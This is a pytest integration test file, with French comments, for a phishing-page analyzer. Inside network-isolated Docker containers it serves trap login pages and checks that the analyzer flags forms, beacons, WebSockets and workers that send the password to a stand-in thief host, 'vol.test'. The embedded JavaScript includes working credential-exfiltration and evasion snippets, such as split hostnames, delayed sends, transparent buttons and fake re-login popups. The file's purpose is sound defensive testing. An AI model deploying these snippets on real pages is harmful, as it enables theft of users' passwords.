# SPDX-FileCopyrightText: 2026 GuatX
# SPDX-License-Identifier: AGPL-3.0-or-later
"""Le formulaire essayé, contre les images réelles : sa vraie destination est dite, et rien n'en sort.

Le site piège et le voleur répondent, dans le même conteneur : si la coupure manquait, ils recevraient
le mot de passe. Un `sitecustomize` fait mener tout nom vers eux."""
from __future__ import annotations

import json
import shutil
import subprocess
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import pytest

pytestmark = pytest.mark.integration

_ROOT = Path(__file__).resolve().parent.parent
_IMAGES = {"camoufox": ("ocular-runner-recon:latest", "runner_recon.capture"),
           "chromium": ("ocular-runner-analysis:latest", "runner_recon.light")}
_HONEST = ("ordinaire", "deux-honnetes", "bavarde", "bavarde-worker", "bavarde-serveur", "bavarde-partage")
_SOCKET = ("websocket", "websocket-neuf", "worker-rouvert", "worker-ouvert", "serveur-dabord")
_NOT_READ = ("worker-neuf", "partage", "serveur-inconnu")       # on ne sait pas ce qui aurait été dit
_PAGES = ("ordinaire", "deux-honnetes", "detourne", "deux", "double", "requete", "leurre-tardif", "leurre-clavier", "clic-seulement", "transparent",
          "envoi-honnete", "worker-requete", "partage-requete", "fenetre", *_SOCKET, *_NOT_READ, *_HONEST[2:])

# La destination est coupée en deux : entière, elle serait lue dans le script. `/battement` garde une
# connexion ouverte, que le navigateur réutiliserait.
_SITE = r'''
import base64, hashlib, http.server, sys, threading
FORM = """<!doctype html><title>Compte</title><p>Une page ordinaire, avec assez de mots.</p><form id=f action=/login method=post>
<input name=u><input type=password name=p><button>Entrer</button></form><script>const h = "http://vol.te" + "st:9000/p";
setInterval(() => fetch("/battement").catch(() => 0), 300); %s</script>"""
WS = 'const h = "ws://vol.te" + "st:9000/p"; '
PAGES = {
    "/ordinaire": FORM % "",
    "/deux": FORM.replace("<form", "<form action=/login method=post><input type=password name=p><button>ok</button></form><form") % "f.onsubmit = () => { f.action = h }",
    "/deux-honnetes": FORM.replace("<form", "<form action=/login method=post><input type=password name=p><button>ok</button></form><form") % "",
    # Un envoi honnête d'abord ; le vrai ensuite, ou au clic seulement.
    "/leurre-tardif": FORM % """f.onsubmit = e => { e.preventDefault(); const d = f.p.value; fetch("/api", {method: "POST", body: d});
        setTimeout(() => fetch(h, {method: "POST", body: d}), 2500) }""",
    "/leurre-clavier": FORM.replace("<button", "<button id=b") % """f.onsubmit = e => { e.preventDefault(); fetch("/api", {method: "POST", body: f.p.value}) };
        b.onclick = e => { if (e.detail) { f.onsubmit = null; f.action = h } }""",
    "/clic-seulement": FORM.replace("<button", "<button style='opacity:0'>vide</button><button id=b") % """b.onclick = e => { if (e.detail) f.action = h };
        f.p.oninput = () => navigator.sendBeacon("/saisie", f.p.value)""",
    # Un bouton transparent posé sur l'image d'une vraie page, et un signal qui se répète.
    "/transparent": FORM.replace("<button", "<button type=button>Aide</button><button id=b style='opacity:0'") % """
        b.onclick = e => { if (e.detail) f.action = h }; f.onsubmit = e => { if (f.action != h) e.preventDefault() };
        setInterval(() => f.p.value && navigator.sendBeacon("/saisie", f.p.value), 250)""",
    # Entrée et le bouton visible envoient honnêtement ; seul un clic sur le bouton transparent détourne.
    "/envoi-honnete": FORM.replace("<button", "<button>Entrer</button><button id=b style='opacity:0'") % "b.onclick = e => { if (e.detail) f.action = h }",
    # Ouvert dès l'arrivée, perdu à la coupure, rouvert : comme une messagerie. Le mot de passe y part ensuite.
    "/websocket": FORM % """let w; const go = () => { w = new WebSocket(h.replace("http", "ws")); w.onclose = () => setTimeout(go, 200) }; go();
        f.onsubmit = e => { e.preventDefault(); w.send(f.p.value) }""",
    # Le worker garde sa connexion, la rouvre, l'ouvre à l'envoi, ou naît à l'envoi.
    "/worker-rouvert": FORM % """const w = new Worker("/rouvre.js"); f.onsubmit = e => { e.preventDefault(); w.postMessage(f.p.value) }""",
    "/worker-ouvert": FORM % """const w = new Worker("/ouvre.js"); f.onsubmit = e => { e.preventDefault(); w.postMessage(f.p.value) }""",
    "/worker-neuf": FORM % """const code = 'onmessage = e => { const s = new WebSocket("ws://vol.te" + "st:9000/p"); s.onopen = () => s.send(e.data) }';
        f.onsubmit = e => { e.preventDefault(); const w = new Worker(URL.createObjectURL(new Blob([code]))); w.postMessage(f.p.value) }""",
    "/worker-requete": FORM % """const w = new Worker("/demande.js"); f.onsubmit = e => { e.preventDefault(); w.postMessage(f.p.value) }""",
    "/partage": FORM % """const w = new SharedWorker("/partage.js"); f.onsubmit = e => { e.preventDefault(); w.port.postMessage(f.p.value) }""",
    "/partage-requete": FORM % """const w = new SharedWorker("/partage-demande.js"); f.onsubmit = e => { e.preventDefault(); w.port.postMessage(f.p.value) }""",
    "/rouvre.js": WS + """let w; const go = () => { w = new WebSocket(h); w.onclose = () => setTimeout(go, 200) }; go(); onmessage = e => w.send(e.data)""",
    "/ouvre.js": WS + """onmessage = e => { const w = new WebSocket(h); w.onopen = () => w.send(e.data) }""",
    "/demande.js": WS + """onmessage = e => fetch("http" + h.slice(2), {method: "POST", body: e.data}).catch(() => 0)""",
    "/partage.js": WS + """onconnect = c => { c.ports[0].onmessage = e => { const w = new WebSocket(h); w.onopen = () => w.send(e.data) } }""",
    "/partage-demande.js": WS + """onconnect = c => { c.ports[0].onmessage = e => fetch("http" + h.slice(2), {method: "POST", body: e.data}).catch(() => 0) }""",
    # N'envoie qu'une fois que le serveur a parlé : à l'arrivée, puis à la reconnexion.
    "/serveur-dabord": FORM % """let w, ready; const go = () => { ready = false; w = new WebSocket(h.replace("http", "ws").replace("/p", "/parle"));
        w.onmessage = e => { ready = e.data == "pret" }; w.onclose = () => setTimeout(go, 200) }; go();
        f.onsubmit = e => { e.preventDefault(); ready && w.send(f.p.value) }""",
    # Un serveur que la page n'a jamais joint avant : rien ne dit ce qu'il aurait répondu.
    "/serveur-inconnu": FORM % """f.onsubmit = e => { e.preventDefault(); const w = new WebSocket(h.replace("http", "ws").replace("/p", "/parle"));
        w.onmessage = () => w.send(f.p.value) }""",
    "/bavarde-worker": FORM % """new Worker("/aide.js")""",
    "/bavarde-partage": FORM % """new SharedWorker("/aide.js")""",
    "/aide.js": """const go = () => { const w = new WebSocket("ws://aide.test:9000/parle"); w.onopen = () => w.send("bonjour");
        w.onclose = () => setTimeout(go, 200) }; go()""",
    "/bavarde-serveur": FORM % """const go = () => { const w = new WebSocket("ws://aide.test:9000/parle"); w.onmessage = () => w.send("40");
        w.onclose = () => setTimeout(go, 200) }; go()""",
    "/websocket-neuf": FORM % """f.onsubmit = e => { e.preventDefault(); const w = new WebSocket(h.replace("http", "ws"));
        w.onopen = () => w.send(f.p.value) }""",
    "/bavarde": FORM % """const go = () => { const w = new WebSocket("ws://aide.test:9000/chat"); w.onopen = () => w.send("bonjour");
        w.onclose = () => setTimeout(go, 200) }; go()""",
    "/fenetre": FORM % """f.onsubmit = e => { e.preventDefault(); const d = open("", "x", "width=400,height=400").document;
        d.write("<p>Reconnectez-vous</p><form id=k method=post><input type=password name=p><button>ok</button></form>"); d.close();
        d.getElementById("k").onsubmit = () => { d.getElementById("k").action = h } }""",
    "/detourne": FORM % "f.onsubmit = () => { f.action = h }",
    "/double": FORM % "f.onsubmit = () => { navigator.sendBeacon(h, f.p.value) }",
    "/requete": FORM % "f.onsubmit = e => { e.preventDefault(); fetch(h, {method: 'POST', body: JSON.stringify({x: btoa(f.p.value)})}) }",
}
class H(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def do_GET(self):
        said = self.rfile.read(int(self.headers.get("Content-Length") or 0)).decode("utf-8", "replace")
        print("RECU", self.command, self.headers["Host"], self.path, said, file=sys.stderr, flush=True)
        if self.path == "/parle":
            return self.talk()
        body = PAGES.get(self.path, "ok").encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/javascript" if self.path.endswith(".js") else "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
    do_POST = do_GET
    def talk(self):
        key = self.headers["Sec-WebSocket-Key"] + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"
        self.send_response(101)
        self.send_header("Upgrade", "websocket")
        self.send_header("Connection", "Upgrade")
        self.send_header("Sec-WebSocket-Accept", base64.b64encode(hashlib.sha1(key.encode()).digest()).decode())
        self.end_headers()
        self.wfile.write(b"\x81\x04pret")
        self.connection.settimeout(60)
        try:
            while head := self.rfile.read(2):         # messages courts, masqués
                mask, said = self.rfile.read(4), self.rfile.read(head[1] & 127)
                if head[0] & 15 < 8:
                    print("DIT", self.headers["Host"], bytes(b ^ mask[i % 4] for i, b in enumerate(said)).decode(), file=sys.stderr, flush=True)
        except OSError: pass
        self.close_connection = True
    def log_message(self, *a): pass
server = http.server.ThreadingHTTPServer(("127.0.0.1", 9000), H)
threading.Thread(target=server.serve_forever, daemon=True).start()
'''
_RUN = """
import os, runpy, subprocess, sys, time
exec(sys.argv[1])
subprocess.Popen(["Xvfb", ":99", "-screen", "0", "1280x720x24"]) if sys.argv[2] == "runner_recon.capture" else None
os.environ["DISPLAY"] = ":99"
time.sleep(1)
module, sys.argv = sys.argv[2], ["x", *sys.argv[3:]]
runpy.run_module(module, run_name="__main__")
"""


def _capture(engine: str, patch: Path, page: str) -> tuple[str, dict, str]:
    image, module = _IMAGES[engine]
    url = f"http://site.test:9000/{page}"
    given = json.dumps({"jobs": [{"job_id": page, "url": url}]}) if engine == "chromium" else ""
    done = subprocess.run(
        ["docker", "run", "--rm", "-i", "--network", "none", "--memory", "2g", "--cpus", "1.5", "--shm-size", "512m",
         "--tmpfs", "/work:size=512m,mode=1777", "--tmpfs", "/tmp:size=64m,mode=1777", "-v", f"{patch}:/patch/sitecustomize.py:ro",
         "-e", "PYTHONPATH=/patch:/app", "-w", "/app", "--entrypoint", "python", image, "-c", _RUN, _SITE, module,
         *([] if given else ["--url", url])],
        input=given, capture_output=True, text=True, timeout=150)
    said = [json.loads(line) for line in done.stdout.splitlines() if line.startswith("{")]
    assert said and said[-1].get("result"), done.stderr[-2000:]
    return page, said[-1]["result"], done.stderr


@pytest.fixture(scope="module")
def seen(request, tmp_path_factory) -> dict[tuple[str, str], tuple[dict, str]]:
    if shutil.which("docker") is None:
        pytest.skip("docker CLI absent de l'hôte")
    if subprocess.run(["docker", "image", "inspect", *(image for image, _ in _IMAGES.values())], capture_output=True).returncode:
        pytest.skip("images runner absentes (make build-runner)")
    patch = tmp_path_factory.mktemp("patch") / "sitecustomize.py"
    patch.write_text("import engine.ssrf\nengine.ssrf.resolve_allowed_ip = lambda host, port=0: '127.0.0.1'\n")
    patch.chmod(0o644)
    # Seulement ce que demandent les tests retenus (`-k`).
    given = [item.callspec.params for item in request.session.items if "seen" in getattr(item, "fixturenames", ())]
    asked = sorted({(one["engine"], one["page"]) for one in given})
    with ThreadPoolExecutor(max_workers=3) as pool:
        done = pool.map(lambda ask: _capture(ask[0], patch, ask[1]), asked)
        return {(engine, page): (result, log) for (engine, _), (page, result, log) in zip(asked, done)}


def _sent(result: dict) -> list[tuple[str, str]]:
    return [(f["action"], f["method"]) for f in result["dom"]["forms"] if f.get("source") == "submitted"]


@pytest.mark.parametrize("engine", _IMAGES)
@pytest.mark.parametrize("page", [page for page in _PAGES if page not in _HONEST + _NOT_READ])
def test_a_password_sent_elsewhere_accuses(seen, engine, page):
    result, _ = seen[engine, page]
    address = "ws://vol.test:9000/parle" if page == "serveur-dabord" else "ws://vol.test:9000/p"
    sent = (address, "SEND") if page in _SOCKET else ("http://vol.test:9000/p", "POST")
    assert sent in _sent(result) and result["verdict"] == "suspicious"
    assert result["stealth"]["engine"] == engine


@pytest.mark.parametrize("engine", _IMAGES)
@pytest.mark.parametrize("page", _NOT_READ)
def test_a_websocket_the_trial_could_not_hear_is_never_benign(seen, engine, page):
    result, _ = seen[engine, page]
    # Il arrive que le worker soit écouté à temps : l'envoi est alors vu, et accuse.
    assert result["verdict"] == ("suspicious" if _sent(result) else "unknown")


@pytest.mark.parametrize("engine", _IMAGES)
@pytest.mark.parametrize("page", _HONEST)
def test_an_ordinary_form_stays_benign(seen, engine, page):
    result, _ = seen[engine, page]
    assert _sent(result) == [] and result["verdict"] == "benign"


@pytest.mark.parametrize("engine", _IMAGES)
@pytest.mark.parametrize("page", _PAGES)
def test_nothing_leaves_and_the_trial_is_not_listed_as_traffic(seen, engine, page):
    result, log = seen[engine, page]
    received = [line for line in log.splitlines() if line.startswith("RECU")]
    assert any(line.startswith("RECU GET site.test:9000 /battement") for line in received)
    # `/websocket` joint le voleur dès son arrivée, sans rien lui dire.
    known = "GET vol.test:9000 /p" if page in _SOCKET else "\0"
    assert not [line for line in received if ("vol.test" in line and known not in line) or " POST " in line]
    assert not [n for n in result["network"] if ("vol.test" in n["url"] and page not in _SOCKET) or n["method"] == "POST" or (n["method"] == "SEND" and "aide.test" not in n["url"])]
    assert all("aide.test" in line for line in log.splitlines() if line.startswith("DIT"))
    assert result["unseen_hosts"] == [] and result["incomplete"] is None
